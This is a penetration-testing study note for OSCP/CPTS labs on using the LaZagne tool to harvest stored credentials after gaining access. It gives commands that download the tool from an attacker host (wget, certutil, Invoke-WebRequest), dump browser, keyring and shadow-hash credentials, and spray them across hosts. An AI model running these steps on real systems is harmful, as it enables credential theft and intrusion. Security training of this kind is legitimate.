# LaZagne — Linux & Windows Credential Recovery

LaZagne pulls credentials that apps store locally (browsers, databases, SSH clients, Wi-Fi, keyrings, Credential Manager, etc.). Use it in **post-exploitation**, after the manual hunt ([[linux]] §3.7 · [[windows]] credential hunting · [[0.7 cred_harvesting]] §4).

**Workflow:** get the right build → transfer to target → run → read results → try every credential.

> **Contents** [[#Step 1 — Get the Right Build|1 Get]] · [[#Step 2 — Transfer to the Target|2 Transfer]] · [[#Step 3 — Run It|3 Run]] · [[#Step 4 — Read the Output|4 Read]] · [[#Troubleshooting|Troubleshooting]] · [[#Exam Tips (OSCP / CPTS)|Exam Tips]]

> 📝 **Linux and Windows use different builds.** Linux = the Python source (`laZagne.py` + the `lazagne/` folder). Windows = the standalone `.exe`. Don't copy the Linux source to Windows.

---

## Step 1 — Get the Right Build

**Repository:** [https://github.com/AlessandroZ/LaZagne](https://github.com/AlessandroZ/LaZagne) · **Releases:** [https://github.com/AlessandroZ/LaZagne/releases](https://github.com/AlessandroZ/LaZagne/releases)

|Target|Files you need|
|---|---|
|Linux (Python 3 on target)|`Linux/laZagne.py` + the **whole** `Linux/lazagne/` folder|
|Linux, no Python on target|A standalone Linux binary built with PyInstaller on your machine|
|Windows|Standalone `LaZagne.exe` from Releases (asset filename may vary)|

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# Linux source
git clone https://github.com/AlessandroZ/LaZagne.git
cd LaZagne
# check the structure: Linux/lazagne/  Linux/laZagne.py  Linux/lazagne.spec
ls Linux/
```

---

## Step 2 — Transfer to the Target

More transfer methods → [[file_transfers]]. Find your VPN IP first:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# tun0 address, e.g. 10.10.14.72
ip -br a
```

### A. Linux target

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
cd ~/LaZagne
# zip the COMPLETE Linux folder (not just laZagne.py)
zip -r lazagne-linux.zip Linux/
python3 -m http.server 8000
```

```bash
# ── TARGET MACHINE (Linux) ────────────────────────────────────
cd /tmp
wget http://10.10.14.72:8000/lazagne-linux.zip
unzip lazagne-linux.zip
# run from INSIDE the folder that holds lazagne/
cd /tmp/Linux
ls
```

Expected structure:

```
/tmp/Linux/
├── lazagne/
│   ├── config/
│   └── softwares/
├── laZagne.py
└── lazagne.spec
```

### B. Windows target

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# put the downloaded LaZagne.exe in a folder you serve
mkdir -p ~/lazagne-transfer
cp ~/Downloads/LaZagne.exe ~/lazagne-transfer/
cd ~/lazagne-transfer
python3 -m http.server 8000
```

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
mkdir C:\Tools\LaZagne
cd C:\Tools\LaZagne
# filename is case-sensitive on the Python server (404 otherwise)
Invoke-WebRequest -Uri http://10.10.14.72:8000/LaZagne.exe -OutFile LaZagne.exe
dir
```

```cmd
:: ── TARGET MACHINE (cmd) — alternative ────────────────────────
certutil -urlcache -f http://10.10.14.72:8000/LaZagne.exe LaZagne.exe
```

---

## Step 3 — Run It

### Linux

```bash
# ── TARGET MACHINE (Linux) — from /tmp/Linux ──────────────────
python3 laZagne.py --help
# all modules
python3 laZagne.py all
# browsers only
python3 laZagne.py browsers
# save output: -oN text · -oJ JSON · -oA both
python3 laZagne.py all -oN
```

|Method|Needs|
|---|---|
|`python3 laZagne.py all`|Python 3 + the complete source folder|
|`./laZagne all`|Linux standalone binary (`chmod +x` first)|

### Windows

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
.\LaZagne.exe --help
# all modules
.\LaZagne.exe all
# browsers only
.\LaZagne.exe browsers
# save output: -oN text · -oJ JSON · -oA all formats
.\LaZagne.exe all -oN
```

### Which user to run as

|Run as|Finds|
|---|---|
|The current user (run this first)|That user's browser, keyring and app passwords|
|root / admin (Linux `sudo`, Windows elevated)|Adds system stores (e.g. `/etc/shadow` hashes, other users' files), but can change **whose** files are checked|

> Run it **twice** if you can: once as the user, once elevated. They return different results.

---

## Step 4 — Read the Output

|Line|Means|Next|
|---|---|---|
|`[+] Password found !!!` + `Login` / `Password` (+ `URL`)|Plaintext credential|Add to the creds table → try with `su`, SSH, RDP/WinRM, other hosts ([[credentials]])|
|`[+] Hash found !!!` with `$6$…`, `$y$…`|Shadow hash (needs root)|Crack → [[john]] / [[hashcat]]|
|`Hash: !!:…` or `*`|Locked account, no password|Ignore|
|`[+] 0 passwords have been found`|Nothing in the **supported** stores|Doesn't mean no creds — keep hunting manually|

---

## Troubleshooting

|Error / Problem|Cause|Fix|
|---|---|---|
|`ModuleNotFoundError: No module named 'lazagne'`|Only `laZagne.py` transferred, or running it from the wrong folder|Transfer the whole `Linux/` folder; `cd /tmp/Linux` then run|
|`404 File not found`|Wrong filename / case, or server started in another folder|`ls` on the attacker, match the URL exactly|
|`Connection refused`|HTTP server not running / wrong IP|Restart `python3 -m http.server 8000`, check `ip -br a`|
|`unzip: command not found`|unzip missing on target|`python3 -m zipfile -e lazagne-linux.zip .`|
|`Permission denied`|Binary not executable|`chmod +x laZagne`|
|Missing Python dependency|Module not installed on target|Read the import error; install it if possible, or use a standalone binary|
|Windows `.exe` deleted / blocked|Defender flags it|Expected — use an isolated, authorized lab VM; fall back to the manual methods in [[0.7 cred_harvesting]]|

**Common mistake — wrong folder:**

```
/tmp/
├── laZagne.py        ← running this one fails
└── Linux/
    └── lazagne/
```

```bash
# fix: run the copy that sits next to lazagne/
cd /tmp/Linux
python3 laZagne.py all
```

---

## Exam Tips (OSCP / CPTS)

- **Manual first:** configs, `.bash_history`, `.ssh/`, env variables, app configs ([[linux]] §3.7 · [[windows]]). LaZagne only checks the stores it supports — empty output ≠ no credentials.
- **Match the build to the OS:** Linux source for Linux, `.exe` for Windows.
- **Transfer the whole folder** on Linux, and run from inside it.
- **Use `/tmp`** (Linux) or a folder you own (Windows) — usually writable by normal users.
- **Start the HTTP server first**, on your VPN IP (`ip -br a`).
- **Run as user, then elevated** — different stores, different results.
- **Every hit = spray it:** try each credential against other users, services and hosts ([[netexec]] · [[hydra]]).
- **OSCP:** fine to use — it isn't Metasploit or a mass scanner. Expect AV to catch the Windows `.exe`; know the manual routes in [[0.7 cred_harvesting]].
- **CPTS:** no restrictions; useful on every foothold.
- **Report it:** where the credential was stored, whose account it is, and why the storage was insecure.

> **My HTB workflow:** enumerate manually → inspect configs and home folders → spot credential storage → transfer LaZagne if useful → run → test every credential found.